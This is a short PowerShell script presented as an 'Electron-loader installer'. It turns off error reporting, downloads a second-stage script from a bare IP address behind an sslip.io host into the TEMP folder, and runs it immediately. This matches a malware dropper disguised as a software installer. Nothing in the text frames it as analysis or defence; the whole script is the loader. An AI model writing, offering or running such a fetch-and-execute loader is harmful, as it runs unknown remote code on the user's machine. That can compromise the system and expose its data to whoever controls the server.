# Electron-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Electron-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Electron-loader.ps1' -OutFile $p
& $p
